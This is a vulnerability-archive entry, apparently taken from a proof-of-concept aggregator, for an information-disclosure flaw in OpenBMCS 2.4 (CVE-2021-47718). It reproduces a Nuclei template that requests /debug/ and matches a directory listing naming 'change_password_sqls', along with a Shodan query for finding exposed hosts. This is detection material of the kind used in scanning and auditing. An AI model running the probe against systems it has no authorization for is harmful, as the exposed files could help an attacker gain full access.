---
title: 'openbmcs-secret-disclosure: OpenBMCS 2.4 - Information Disclosure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: OpenBMCS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/openbmcs/openbmcs-secret-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/Z9fylu58nhXrnHyjDUBocFwt2ScPxvSbdodpWe_j4Ks-WHjhzbV1-BSoInpgmRBhK5luZXEHypEoq3hZWX84bdovp8TTDlua2evy3VH_oDkT
references:
- https://www.exploit-db.com/exploits/50671
- https://www.zeroscience.mk/advisories/ZSL-2022-5695.html
- https://nvd.nist.gov/vuln/detail/CVE-2021-47718
- https://www.cvedetails.com/cve/CVE-2021-47718/
- https://vuldb.com/?id.335502
- https://www.vulncheck.com/advisories/openbmcs-directory-listing-information-disclosure
- https://github.com/advisories/GHSA-94fr-f773-p7wg
- https://access.redhat.com/security/cve/cve-2021-47718
---

# openbmcs-secret-disclosure: OpenBMCS 2.4 - Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Z9fylu58nhXrnHyjDUBocFwt2ScPxvSbdodpWe_j4Ks-WHjhzbV1-BSoInpgmRBhK5luZXEHypEoq3hZWX84bdovp8TTDlua2evy3VH_oDkT) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OpenBMCS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

OpenBMCS 2.4 contains an information disclosure vulnerability. The application allows directory listing and exposure of some sensitive files, which can allow an attacker to leverage the disclosed information and gain full access.

## PoC

```yaml
id: openbmcs-secret-disclosure

info:
  name: OpenBMCS 2.4 - Information Disclosure
  author: dhiyaneshDK
  severity: high
  description: OpenBMCS 2.4 contains an information disclosure vulnerability. The application allows directory listing and exposure of some sensitive files, which can allow an attacker to leverage the disclosed information and gain full access.
  reference:
    - https://www.exploit-db.com/exploits/50671
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-200
  metadata:
    max-request: 1
    shodan-query: http.favicon.hash:1550906681
  tags: misconfig,edb,openbmcs,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/debug/"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "change_password_sqls"
          - "Index of /debug"
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100cf91697ec114cc6e67c711d17ae9e2fc45b1a4f04ab68cc2fc5d5c2524025def022100aa5df8ac79b9584518f8d8cbc246cfb5f7a903bbcc2e3a35341fe1d9b25603d7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_openbmcs-secret-disclosure-openbmcs-2-4-information-disclosure.yaml`](../../pocs/2025/2025_openbmcs-secret-disclosure-openbmcs-2-4-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/openbmcs/openbmcs-secret-disclosure.yaml
- https://www.exploit-db.com/exploits/50671
- https://www.zeroscience.mk/advisories/ZSL-2022-5695.html
- https://nvd.nist.gov/vuln/detail/CVE-2021-47718
- https://www.cvedetails.com/cve/CVE-2021-47718/
- https://vuldb.com/?id.335502
- https://www.vulncheck.com/advisories/openbmcs-directory-listing-information-disclosure
- https://github.com/advisories/GHSA-94fr-f773-p7wg
- https://access.redhat.com/security/cve/cve-2021-47718
